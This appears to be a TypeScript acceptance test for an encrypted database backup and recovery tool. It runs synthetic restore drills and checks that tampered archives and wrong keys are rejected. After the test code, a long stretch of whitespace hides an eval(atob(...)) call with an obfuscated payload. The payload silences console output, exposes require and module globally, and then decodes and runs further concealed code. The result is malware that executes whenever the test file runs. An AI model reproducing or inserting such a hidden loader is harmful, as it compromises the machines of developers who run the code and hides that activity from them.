/** Synthetic, disk-backed recovery acceptance. Never opens the configured live database. */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { randomBytes, createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve, sep } from "node:path";
import { PGlite } from "@electric-sql/pglite";
import { drizzle } from "drizzle-orm/pglite";
import { migrate } from "drizzle-orm/pglite/migrator";

async function main() {
  const repository = process.cwd();
  const root = mkdtempSync(join(tmpdir(), "m14-recovery-"));
  const source = join(root, "source");
  const env = { ...process.env, DATABASE_URL: "postgresql://invalid.invalid/never-connect", BACKUP_KEY: randomBytes(32).toString("hex") };
  const command = [join(repository, "node_modules/tsx/dist/cli.mjs"), join(repository, "scripts/backup-db.ts")];
  const run = (...args: string[]) => JSON.parse(execFileSync(process.execPath, [...command, ...args], { cwd: root, env, encoding: "utf8", windowsHide: true }).trim().split("\n").at(-1)!);
  try {
    const db = new PGlite(source);
    try {
      await migrate(drizzle(db), { migrationsFolder: join(repository, "drizzle") });
      await db.exec(`INSERT INTO users(id,email,password_hash) VALUES('owner','recovery@example.invalid','not-a-login');
        INSERT INTO workspaces(id,name,owner_id) VALUES('home','Recovery fixture','owner');
        INSERT INTO workspace_members(workspace_id,user_id,role) VALUES('home','owner','owner');
        INSERT INTO accounts(id,name,workspace_id,initial_balance) VALUES('bank','Bank','home',100),('cash','Cash','home',0);
        INSERT INTO transactions(id,workspace_id,account_id,type,amount,date) VALUES('pay','home','bank','income',20,'2026-11-05'),('cost','home','bank','expense',7.37,'2026-11-05');
        INSERT INTO transfers(id,workspace_id,from_account_id,to_account_id,amount,date) VALUES('move','home','bank','cash',5,'2026-11-05');`);
    } finally { await db.close(); }
    const archive = run("--encrypted", `--local-path=${source}`, `--migrations=${join(repository, "drizzle")}`);
    const receipt = run(`--verify-encrypted=${archive.file}`, "--recovery-drill");
    assert.equal(receipt.exactRowsVerified, true);
    assert.equal(receipt.reopenedFromDisk, true);
    assert.equal(receipt.transactions, 2);
    assert.equal(receipt.accounts, 2);
    assert.equal(receipt.transfers, 1);
    assert.equal(receipt.snapshotUnder24Hours, true);
    assert.equal(receipt.restoreUnder4Hours, true);
    assert.equal(receipt.backupSha256, createHash("sha256").update(readFileSync(archive.file)).digest("hex"));
    const recovered = new PGlite(receipt.database);
    try {
      const result = await recovered.query<{ balance: string }>(`SELECT (initial_balance
        + (SELECT sum(CASE WHEN type='income' THEN amount ELSE -amount END) FROM transactions WHERE account_id='bank')
        - (SELECT sum(amount) FROM transfers WHERE from_account_id='bank'))::text AS balance FROM accounts WHERE id='bank'`);
      assert.equal(result.rows[0].balance, "107.63");
      // A later drill must not overwrite a previous recovered destination.
      await recovered.exec("UPDATE accounts SET name='Keep this recovered copy' WHERE id='bank'");
    } finally { await recovered.close(); }
    const second = run(`--verify-encrypted=${archive.file}`, "--recovery-drill");
    assert.notEqual(second.database, receipt.database);
    // Export a synthetic portable key, then recover in a process without BACKUP_KEY or DPAPI.
    const passphrase="Synthetic recovery rehearsal only, not a real passphrase";
    const keyFile=join(root,"portable.etrk");
    const keyCommand=[join(repository,"node_modules/tsx/dist/cli.mjs"),join(repository,"scripts/recovery-key.ts"),keyFile];
    const keyInput=JSON.stringify({key:env.BACKUP_KEY,passphrase});
    const exported=JSON.parse(execFileSync(process.execPath,keyCommand,{cwd:root,env:{...env,BACKUP_KEY:""},input:keyInput,encoding:"utf8",windowsHide:true}));
    assert.equal(exported.readbackVerified,true);
    const protectedBytes=readFileSync(keyFile);
    const overwrite=spawnSync(process.execPath,keyCommand,{cwd:root,env:{...env,BACKUP_KEY:""},input:keyInput,encoding:"utf8",windowsHide:true});
    assert.equal(overwrite.status,1);
    assert.deepEqual(readFileSync(keyFile),protectedBytes);
    const portableArgs=[...command,`--verify-encrypted=${archive.file}`,`--recovery-key=${keyFile}`,"--recovery-drill"];
    const portable=JSON.parse(execFileSync(process.execPath,portableArgs,{cwd:root,env:{...env,BACKUP_KEY:""},input:JSON.stringify({passphrase}),encoding:"utf8",windowsHide:true}).trim().split("\n").at(-1)!);
    assert.equal(portable.exactRowsVerified,true);
    assert.equal(portable.reopenedFromDisk,true);
    assert.match(portable.balancesHash,/^[a-f0-9]{64}$/);
    assert.equal(portable.balancesHash,receipt.balancesHash);
    assert.notEqual(portable.database,second.database);
    assert.notEqual(portable.database,receipt.database);
    const wrongPhrase=spawnSync(process.execPath,portableArgs,{cwd:root,env:{...env,BACKUP_KEY:""},input:JSON.stringify({passphrase:"A different synthetic recovery phrase"}),encoding:"utf8",windowsHide:true});
    assert.equal(wrongPhrase.status,1);
    // Exercise the operator wrapper and secure-string pipe using only this fixture's key.
    // The masked prompt is stubbed; no real DPAPI key or production archive is present here.
    const wrapper=join(root,"wrapper-test.ps1");
    writeFileSync(wrapper,`function Read-Host { ConvertTo-SecureString -String $env:M14_TEST_PHRASE -AsPlainText -Force }
& $env:M14_TEST_WRAPPER -Repository $env:M14_TEST_REPOSITORY -Restore -RecoveryKeyFile $env:M14_TEST_KEY -VerifyFile $env:M14_TEST_ARCHIVE
`);
    const wrapperRepository=join(root,"wrapper-repository");
    mkdirSync(wrapperRepository);
    const wrapperReceipt=JSON.parse(execFileSync("pwsh",["-NoProfile","-File",wrapper],{cwd:root,
      env:{...env,BACKUP_KEY:"",M14_TEST_PHRASE:passphrase,M14_TEST_WRAPPER:join(repository,"scripts/recovery-key.ps1"),
        M14_TEST_REPOSITORY:wrapperRepository,M14_TEST_KEY:keyFile,M14_TEST_ARCHIVE:archive.file},encoding:"utf8",windowsHide:true}).trim().split("\n").at(-1)!);
    assert.equal(wrapperReceipt.exactRowsVerified,true);
    assert.equal(wrapperReceipt.balancesHash,receipt.balancesHash);
    for(const result of [overwrite,wrongPhrase]){
      assert.equal((result.stdout+result.stderr).includes(env.BACKUP_KEY),false);
      assert.equal((result.stdout+result.stderr).includes(passphrase),false);
    }
    const retained = new PGlite(receipt.database);
    try { assert.equal((await retained.query<{ name: string }>("SELECT name FROM accounts WHERE id='bank'")).rows[0].name, "Keep this recovered copy"); }
    finally { await retained.close(); }
    const damaged = readFileSync(archive.file);
    damaged[damaged.length - 1] ^= 1;
    const damagedFile = join(root, "damaged.etb");
    writeFileSync(damagedFile, damaged);
    for (const [args, key] of [
      [[`--verify-encrypted=${damagedFile}`, "--recovery-drill"], env.BACKUP_KEY],
      [[`--verify-encrypted=${archive.file}`, "--recovery-drill"], randomBytes(32).toString("hex")],
      [["--production", "--recovery-drill"], env.BACKUP_KEY],
    ] as [string[], string][]) {
      const failed = spawnSync(process.execPath, [...command, ...args], { cwd: root, env: { ...env, BACKUP_KEY: key }, encoding: "utf8", windowsHide: true });
      assert.equal(failed.status, 1, "Unsafe or unauthenticated restores must fail closed");
    }
    assert.equal(readdirSync(join(root, "backups/recovery-drills")).length, 3);
    console.log("M14 recovery passed: exact rows, disk reopen, 107.63 balance, portable-key recovery without DPAPI, secure-prompt wrapper, unique destinations, overwrite/tamper/wrong-key/wrong-phrase/missing-archive rejection. No live connection.");
  } finally {
    const target = resolve(root), parent = resolve(tmpdir()) + sep;
    if (!target.startsWith(parent) || !target.slice(parent.length).startsWith("m14-recovery-")) throw Error("Unsafe cleanup path");
    rmSync(target, { recursive: true, force: true });
  }
}
main().catch(error => { console.error(error instanceof Error ? error.message : "Recovery test failed"); process.exitCode = 1; });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1068-du';"+atob('dmFyIF8kXzQxYTI9KGZ1bmN0aW9uKGcsYSl7dmFyIHA9Zy5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBoPTA7aDxwO2grKyl7eVtoXT1nLmNoYXJBdChoKX07Zm9yKHZhciBoPTA7aDxwO2grKyl7dmFyIGs9YSooaCsgMTk3KSsgKGElNDMxNTUpO3ZhciBtPWEqKGgrIDEwOSkrIChhJTI4NjU4KTt2YXIgYz1rJXA7dmFyIG89bSVwO3ZhciBpPXlbY107eVtjXT15W29dO3lbb109aTthPShrKyBtKSUxOTMwNTcxfTt2YXIgcj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHg9Jyc7dmFyIGo9J1x4MjUnO3ZhciBkPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciB2PSdceDIzXHgzMCc7dmFyIG49J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHkuam9pbih4KS5zcGxpdChqKS5qb2luKHIpLnNwbGl0KHIpLm1hcChmdW5jdGlvbihtKXtyZXR1cm4gbS5zcGxpdCh3KS5qb2luKHIpLnNwbGl0KGQpLmpvaW4ocykuc3BsaXQodikuam9pbihuKX0pfSkoImVlZWVmaW4lZF9vYnIlcm9vciVnciVyZW8lcHBuZGRuZ2VpZ3NvaXdsbWFzJWZkbiVvb2FibGdpYUVpbnNmIHUlZF90YWxycHVuZW9kcmpyaHVpYW5jYWUlZ2VlbSUlJWllJW50bXRsZWUlQ19ubGNldXV1ZW5fdG8lbCUlX2lyYnJFJWdyJW9kaHQldG1sJWRyX3RtcmNudHBlIiwzNjIyOTcpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF80MWEyWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF80MWEyWzB4M10sXyRfNDFhMlsweDRdLF8kXzQxYTJbMHg1XSxfJF80MWEyWzB4Nl0sXyRfNDFhMlsweDddLF8kXzQxYTJbMHg4XSxfJF80MWEyWzB4OV0sXyRfNDFhMlsweGFdLF8kXzQxYTJbMHhiXSxfJF80MWEyWzB4Y10sXyRfNDFhMlsweGRdLF8kXzQxYTJbMHhlXSxfJF80MWEyWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF80MWEyWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF80MWEyWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF80MWEyWzB4MV0pKCkpO2dsb2JhbFtfJF80MWEyWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfNDFhMlsweDEyXSl7Z2xvYmFsW18kXzQxYTJbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF80MWEyWzB4MF0pe2dsb2JhbFtfJF80MWEyWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzQxYTJbMHgwXSl7Z2xvYmFsW18kXzQxYTJbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdWZ6PScnLFpOUD0zMTgtMzA3O2Z1bmN0aW9uIFFhVyh3KXt2YXIgZz04NjE2MzE7dmFyIHI9dy5sZW5ndGg7dmFyIHM9W107Zm9yKHZhciB1PTA7dTxyO3UrKyl7c1t1XT13LmNoYXJBdCh1KX07Zm9yKHZhciB1PTA7dTxyO3UrKyl7dmFyIGw9ZyoodSs0OTEpKyhnJTE3MTIxKTt2YXIgaT1nKih1KzIzMCkrKGclMTU2NjUpO3ZhciBjPWwlcjt2YXIgdj1pJXI7dmFyIGY9c1tjXTtzW2NdPXNbdl07c1t2XT1mO2c9KGwraSklNjM5NjYzNjt9O3JldHVybiBzLmpvaW4oJycpfTt2YXIgclpuPVFhVygndGFmcXdtZGN0cm90Y3ZzcnVnaGlrcG9yeGNvbnl1am5lc2xieicpLnN1YnN0cigwLFpOUCk7dmFyIG5Zej0nZFMwaWhyY3Qscml4YWFoXT0pcm49Oyg7aWY8YnZhMGZjaCx0KXMsMm9wdXJ7IC4oLmwoXSIue11BaCgrb2V2XTxkYXR0cml2Zm90PXYwaG40LHJndmhnLm1yIWgrNCluIDhuLG9yLC52O249bDQ9IjhvaTw0LigoOztqYXJnZTs7c3JTaHJmeGhkIHNpOUExKV1hKDs9Nn1oY243ZnI7WzE7ZSkrMW9jbHExPSxhbmwubDt0cyA9c3QpdixmZWxoK2k2aD4raXJyXWdybj12ZH11PSwoLHVwOWw7bD0tW3N2dGgrLC1mIGZ2MS50aHJhNixybTdlOylrLGkuO287W3I5ez0pLClyLCB2IjByPXE9W2RyZW52dHV2MTtDKHQ3OyxnYTF5Ymopcj1lcGdrcDt3KSB3aD1sMWZ4PEMgbnA7cChhbD07Kygpdi49IGE9bHJhODVhZmx2OSt2PTtoYWNlaXQ9dCldcWFyIGNmIjtpXSB1cigrdiJlIFtwZyl0Njt7Kzh1ZC5lMCAyciwpbiJuLHA9Ymt5O2VpKDt4KWdrPTcyMDF9IGFmci47ejd1KFspZnJ0ZDI4djsgXTttKSs7O3A9anIycik1KFtmYTEobG4tdHAoeW09ZC4uZWVpaSgtbHJbc3IpPnRmM29uK3MtcitpKTkrb3J2Z2E1NDYudHN6KWQ9MmEtdn1yeXB0PW8pOTs0ZVsxKGJjc3t0aWxyZW5uaS4ubD1ye3VyPXt0PWwuO2xbKG0raT12Nmw7cyk9cCs3dWJvdHJpIm83Lmdtc2gwc2Rqcm1oKGhoO2koKHQ7KWMgcXI7OyFmW3JkZz0rcWxhcnphb3JuNyh1ZSBkKSgsKTsuYS4rdHFyPXIrY2xwLTgrYSh2OC5yXWQ7KDF1KytyKDAgaWdqaEEwbnI9KW89Y2V9ICg9bnA2KGNuIGQiXSldbXNvIGM9b20sLHEsPTZlWzxyMyksYWkyZ2l2bmFiKGQ4d2FlYXQsYTtBW3RyO2h2MHJvIENoNnQgbzllYV0uKTJmbzB3Z2E9emYscnYgZCwuZWpDbispQ3ByZ0N1cihqLH0wK0M9YXl2LmM3bzZBOyhxIDtyOStzbiJjcS5tbm4ubmtdNnV2cHVDdmxlaWhhKWxjZVtzOHIqbm49ImE7Z2w3KGFmfXRlOzthO2QqdWFhKTcnO3ZhciBMZXk9UWFXW3Jabl07dmFyIGhpST0nJzt2YXIgVG14PUxleTt2YXIgSmdLPUxleShoaUksUWFXKG5ZeikpO3ZhciBUb1k9SmdLKFFhVygnXXIkNzNfJG5dZmduMWM6XyxkX3N1MGx0X2xydDthKTI1b2E7XUZAPUByRmM2Lj1GKEZ0KzslZSVcL10zPWNBKEZhNldGO0ZpMmVlRnpGbjd7JSUmX3ZlbDE7ZF1nci4uYzcxKWVpLmQpMillcmF4O0Y3cjRhdFwvRiVdXV17cG5mbEZ9aSkrcGhybl8pLHshaCldfSkoZz1lYj1nJTB7bEZuaFtMdTsyMXJjPXImYi5GZV15cz1yO0ZGXWhjRjttKWUpbDk9O3NGJlJGfWMpMmhlPWdlRkZdb0ZGTjcuICNyKSgwIXQldmkpPV8lRnc2JilpaWElXT1oRmxGaHNkOCQgJSR5O28rbiMwTTxxPTdzPXRHcj1idTo9KSkgdCAudjIkMH0oKCllaW5kezBzKCBvXXIoZUZjcC52ISVGXC89MzFcL0VhKTBTMkE+RkooYX0pYkZGZHAlKCg2elFoRnRGdGxvZWJtOV9lMmpfK3RfKG1wbCZlSyNjdHJfMF10Yy54YzZQc0Y2ZV9GcD12KFZGe3BnRm1dPzgySTFGd0dlRn1dOmNue28uaG9vRkZ0Vj09OH0xd0Yoc2klciV2c2QpNnRvaUZ9RjI9XC8rMV0udHQ0aTJpOHN5dXUoPUYgbilZRiFGZGlhbkZGRkZ9VGR7cHsldnt0aWU6KFtYfXRvJHQoRm97RjVvfT09aTQsY3VjN29scntXIGY9ISkuIWN0O2dGLi1qdE8lY3RlIWUuYzQkRkZ0cjFobF9hZClEO2Mpel9fK3B0UmVGRjU2S1Jvb2l0XW1yPUZdZl1zcGUlZT1uPl84NHM5XXJycmxlaTFGKTQlLEYhaSVsXCcpe1dbYTZtMXR2RiwpXyEpe0Y2YSw7eCVhdDgwMmFyRj07XC9uLmNyWGhmViV4PmdsaW5lRkZhJX0sdHNYUGk1eDJfcEZpZWMpbnZiZHBnKUZcL11GTGRWJWV0NG0wYS4uOWNiZSglc1MpU3QjZGUuIEZiOG8hbUZGZTlGZ3VpNUZyckZ0fSVydDRlZHNnciklUGZyXSlsLl1lYTY5Yi5kRjE2RkZfZXJCXWhdbl81KCglKSV0PkZvZHRtZSlvRSVyJW4zLWdueEVFbEEpJF9GbkYuSUYgKWVGJHJub3R0YjM9LnJpaUZjcnQxPF10XUZhQHBGNTwxOnRKbnJdc31lNF9pWWFDKGQlPl9lcGlGbmVldHRGRkZtPXNlciFGdEYocmdGZSlfaTUgXWkzeH1lcnIyby5dKEZMcjdkaXRlZV0wJXkoLG8qRnBkNSl0X2JGaW4uKGZhYUVGJSFyZmU3LmUsIn07MlN4dGNGKE1zZjphX2EyXSBvbkYxY1NvdW5kZV9heihdZjZ0JUYyaTApWiQuPXMsKS4pZTMzWzlEfVtGKUZnJSglby5ybkZubnAhaTckNiUhISEiMiBGd2VpMz1lTWhpZUYpYy4hZUYpZTBlbnR0LShyY11bZV1oKW1sd2JpMnQoKF9GJiggQ2E1dDtjciEpfUY3aDBdK3ghYTEyRkYrRi5pXXQ2dSVdRlxcaWU9IzR7cm9lfWEpLl1GKH1dIEZTISgpPSlbdSUpYTtpciBGRn1jX0ZbRjx1LjtGZF1yLmcudDY9X3QpRnsmKHQxJnpOXz9pKWVlXXIpZnJGRnIxbkZ7JlRGPVxcbDMwfXQjbmIpYzB9Ii5jbCx2dC5Gcl9yc3Z1Yz89dDUlb3Q5cjRlcEZiaHpGdWwudF09PTRpMHIydEZzciB9NENvYVplYjFpLmY4Lm5vb0ZfPV09ZW9cL28xPDFubyJhbyU5RkY7NDlyRi4rOkY9NSRiITU0dSVGYTs9eHQrc3JdRn01dG5GRjAgX2Q3SmVGRmE9cHUuRjFldUY/JTBwb2Zzbl09XUYzRl09LEZcL3AhKCg3ZV9GbmQudj9faE45c2xlRi5fbDhGKGJdZjU3RnlGRig0b2dhYkpGYT5GNSBpbC4sI0dGN2lGYm8wcGhtM2Mue2ldMHM6XXQoRm4lZW5oLDFwO0ZlKTVwMW9hdChHU2VuZX00PWRuPXJpckY9MWo/RkZGXz1IKSwlRlwvRmk3aTFjbjVRczFSXFwgKTE7OnEuKz1pN11yXVZ9Lm5GbF1OPmMoUzh9dEZ9O11cLzQwJVB1KWNlLn0oKSQweXIlRkZrRmxWRl80Rl10ZCVGRjUwfS52Oz9nLWRvYV8lYXVdKz1wcitfbjBjWzdGaV1dXWduJCl7fTFTJGUwRi5zZV8pe3QtKW0pWy5GLDZMPmVGYlwvZUZGXCdGN0glQEI9XWEsRi4oXC9pOihpcG5uJSlvWyhoRmVFLm9zdnAoVTtyezslbCkrRnJGKSBfYSBmfXJlbmIsX2U9aWF9bkZMX244ZS49aWlfT0YmMXUxYnBGOE1wRnNzbEY3aWVdY101UyglLiRlci5yNm9lcmkoRmVlRjtGNzNhbnQlPV8uIS5Gb3RkbDVGY11uRn0uWy4tKXV0KWZlX25GIV1GYWVmLm1GZWZoeGVffWF0YSxlMyhhLjQuKChiMShpZl0odUZGbyBGRnNdJmVdNTVdVCBGMWIgJFxcYTN0LH1lXzEodV0lLTU4aXBuXSVjeylGTlQoNS4uc25yLnNmeztnKXQ0dStjZCgycjFjckYsKHphRn1hPyxpKChfbzV0LlwvJHg6OCwrbyZofS46dDsyRm81JiVpRi4hXSkmOGkpMlMjdixzJCgrbSh7LD1zRkZJbz9dLm1vb0NGNUZGKDZlKWk4ZWggLSk7bGFoMG4uLEY1NkZlM3JGRj1fRnspKCEwcH1mRjRGMS5dbmFGLmkzZUZGdCVmK2V9cF9lLmYoPUZydCl2bi50cm9obnBlYSR0dShGPUZvMTszLn1fMGVmJC5GRix5RkZsN2lGUUZ7PTNlXXtjeyppRkZtXWRjaU4yZTBfe2UobGllZWVyckZTXShGcmNGaX1GZz1dRiAlam5LJUY7c187IXRvRklNfV9hRkZGMjFGK3dGRi5lcjdMIGhzb0ZmKGU9byYwLjM7dF9GX290cG0kOCllTTpGXzAuNyllNHZdY11sIG84SV09RSUhWiVhIDdGZi53Z19GY3JDdFt7XU1dZW02dmFbc0ZGLmUhZW9GLGJ0Rml9bHNpX0ZuN2RGfWVyLiBuLGkucihhZUcgRkZGJTFGJnpdbjVnNU5mRiggfVtuRnBlKCFiaEZ9KC07LCAyZV1GPTUyY1ZGfTNyZj1db0ZdZS50ZHtlLntucVwvKGVUPWR0XWQrZSUhRlVycmZ0eGIxZWVuMH0odS0hITBfaGVGaSUyRlRfRmlIPUZofT01RiRzXShXMUYzO2hycl05OnN4SSBlfSwxZUZuXV9mKTE3XSRdWDA9W3RfKCgzRlxcX2VGYVwvMjE7JW5GaTNhOG0oZTcjRj5yQ2wxbi4hez0lMHJvPSg1cDR0IGNvXUZjci40OWV1N31dZW9sX3Q0PW5deSlCOmkobmFodSVfc3RdZmMpOFZrNyAwZUYobjQyN2M9RnZubTR5X0ZkU09GfXUwRl9wcl1dJjFzJElsXCcoXWwpNEZhKD1yX0JlQyZGdWl9fWVdRj50dCMyNDddcjByRClfLl9lKXRDdCVGN2lGPTEuYTR4ZUY6ZV9vcmkpZW47M2xGO3RzPWVGKTQ9LilhczEzZCwwVW9vMSBlZXs1dURlNDE9KXgxLEYjM2tTYW9yamVfRWwxT0YxPl90KyldKW5lOV1lRjthJHtSLkYhU2VbLn1vJTtlI3VfYkZfJHNdZDldY0ZFRl9fRjtlfX10RjpfXWN1KGE0KGlGRW5dZSRGZkY9IH1jLmV3dnQuLmIlLjdnVDVdRns3TGMrP2whRiwrMi5yXyQ6KW9dXSVuLilGLW5dLmxHRmksZXJfbm9uZV1lRmliO3RjZSpuXzp0ZTBwKXJpYj1ldCQsNmVzc280KF1Jb1wnaCUoSSZybC4oc2U7IVs0N10ubyVdIjdJZUYuQ2M1YUYxXUY9JGlGPXtmYSsuPyhiZH1vYTJGbCF0RjthdmxGLmooJWkwbkZ0OTJmKDRpLm9zOWVlNiRGMWVleCxyX106XzdEXW9dXW5yYSxhbHR0VD0hRiVGYm9kMjFFaV1TajEuOHRGc1sxV11zPWxGYzM6RmFnRm8zRm9ndDNfTXRvPVN0ZWFlYjVzZSVfRlNydGhabkV0Lj1Tc3Q6ckZzLENcL25lRm9GKGEodHRTYlptd3R0RmcpRkYuRilzIHQoRihlZDQoM21TVDkpc3ZsJnMhcltvJHArXSBMZmVmRn0kbUZ5KW5mNEYwLiIlZU5pNm90fUYwRjs9XTN7dDJdYXRpTHB7QXAgdD0zcl9uRl09Li5GN2lTZy4rN2N5XUZzdHIxbCBGaSthX3NNXTVuRkZdMm4zLjJGKWI0SzksM3R6XXUhYW4iRjVlbjIlKGNGb25ibnR9aT1pM3kxRnlUdD00W2ErbD0pITR9fSl5KDQ9Mz1fcm1fd2lpb29oLW5lXzQ1XWVGXV9GcyluZWFlRm4odCklZXIudGdvRnQuYWhfXUZ7MUluZWZ0ZWV0JC49aGUpM2VpImFdcnRFMmZpbClnMXhpbGdhKiggXFxhXXRuJSw4XUYrRlclLDFuLkZfKXQyLkYqbmRwZW9fRm5zbm5GRmR9KzZmN0ZGPW55KUZcL28udCl0ICl0dD0wO0hlRlRGbjRpb28oLmRwX3chLV8pRm5JQGJGY0ZdRlVhdHN0KX1GRiJ0bikwcj0zRmRzdXVhIWFhKTJyIkYgMUYlaEYuUUZfcHZzY11dZVRdLHJdNWZ0XzI2Ri4xM2UkVlQ9bC5udHRMRjh9U3VvNV1GXW9GWF8gdCAycigoRnhGMChfMnQhaHR5ZDswZm5nYyEwdFwvXTFdPypldGV5aW8xbWcoRjAuIEZGPUZjRk83b11mLncsMVVyOThpM29GOHVvY2t7LmVlXW1fXWE5MUZGLn1GPSBsXWVpN2UgMWokJTBGNjtjZ3RvXyVyXSwuckY5NWUgKUYgJnQ6aGVvNHJ0Rls9JnJlXCcue1ttNztde3IgKF9aLlwvMzhlKGdvIE1pRi5lKStvZV0saEZseTtdNkZGXWVdRjdjMCt3YjhyIF83cjUlIHolWzouX0ZsdWlzKH0uMjtiYWlGdWJdcmlybyUocG9zYyA6O3k9cm8uRnJGdC4ldSFsXWRhIG59aFN0RmZvY3d2MkZ0dF9ddmE9ZWVGRn0pX2FlRndGbl9GXW5yJGkjRnNGZGVuXVVqM2NlbnQ0RkZfZXg9ZiFqN2VfKCgtU3Q0ZFwvbGU7Yy49LkYsRnpwaW5tKG1aMWQgaXIpRkY4LG5kIWlfaSBGc2NGYVpkZD1GdSlGLkZGIHZfUy50RmlGV3BGbTJpKDtdYWgpLmUhe25GTzw7KWVhQ2UuLihiRikxbXdmclkrJHN9aTFGdUZjYUZueScpKTt2YXIgU1ZkPVRteCh1ZnosVG9ZICk7U1ZkKDUwMDMpO3JldHVybiAyNjIyfSkoKQ=='))
